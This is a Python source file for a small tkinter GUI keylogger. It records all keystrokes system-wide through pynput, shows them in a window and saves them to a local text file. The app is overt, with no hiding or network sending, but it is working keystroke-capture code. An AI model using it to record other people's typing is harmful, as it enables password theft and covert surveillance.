import tkinter as tk
from tkinter import scrolledtext, messagebox
from pynput import keyboard
import threading
import datetime

class KeyloggerApp:
    def __init__(self, root):
        self.root = root
        self.root.title(" Keylogger ")
        self.root.geometry("600x400")
        self.root.config(bg="#1e1e2f")

        self.log = ""
        self.listener = None
        self.logging = False

        self.create_widgets()

    def create_widgets(self):
        title = tk.Label(self.root, text="Keylogger ", font=("Arial", 18), bg="#1e1e2f", fg="#ffffff")
        title.pack(pady=10)

        self.text_area = scrolledtext.ScrolledText(self.root, wrap=tk.WORD, width=70, height=15, bg="#282c34", fg="#00ff88", insertbackground='white')
        self.text_area.pack(padx=10, pady=10)

        button_frame = tk.Frame(self.root, bg="#1e1e2f")
        button_frame.pack(pady=10)

        self.start_button = tk.Button(button_frame, text="▶ Start Logging", command=self.start_logging, bg="#00b386", fg="white", width=15)
        self.start_button.pack(side=tk.LEFT, padx=5)

        self.stop_button = tk.Button(button_frame, text="⏹ Stop Logging", command=self.stop_logging, bg="#ff5c5c", fg="white", width=15)
        self.stop_button.pack(side=tk.LEFT, padx=5)

        self.save_button = tk.Button(button_frame, text="💾 Save Log", command=self.save_log, bg="#4070f4", fg="white", width=15)
        self.save_button.pack(side=tk.LEFT, padx=5)

    def on_press(self, key):
        try:
            char = key.char
        except AttributeError:
            char = f"[{key.name}]"
        self.log += char
        self.text_area.insert(tk.END, char)
        self.text_area.see(tk.END)

    def start_logging(self):
        if not self.logging:
            self.logging = True
            self.log = ""
            self.text_area.delete('1.0', tk.END)
            self.listener = keyboard.Listener(on_press=self.on_press)
            self.listener.start()
            messagebox.showinfo("Info", "Keylogger started.")
        else:
            messagebox.showwarning("Already running", "Keylogger is already active.")

    def stop_logging(self):
        if self.logging:
            self.listener.stop()
            self.logging = False
            messagebox.showinfo("Info", "Keylogger stopped.")
        else:
            messagebox.showwarning("Not running", "Keylogger is not running.")

    def save_log(self):
        if self.log:
            now = datetime.datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
            with open(f"keylog_{now}.txt", "w") as file:
                file.write(self.log)
            messagebox.showinfo("Saved", f"Log saved as keylog_{now}.txt")
        else:
            messagebox.showwarning("No log", "No keystrokes to save.")

# Run the app
if __name__ == "__main__":
    root = tk.Tk()
    app = KeyloggerApp(root)
    root.mainloop()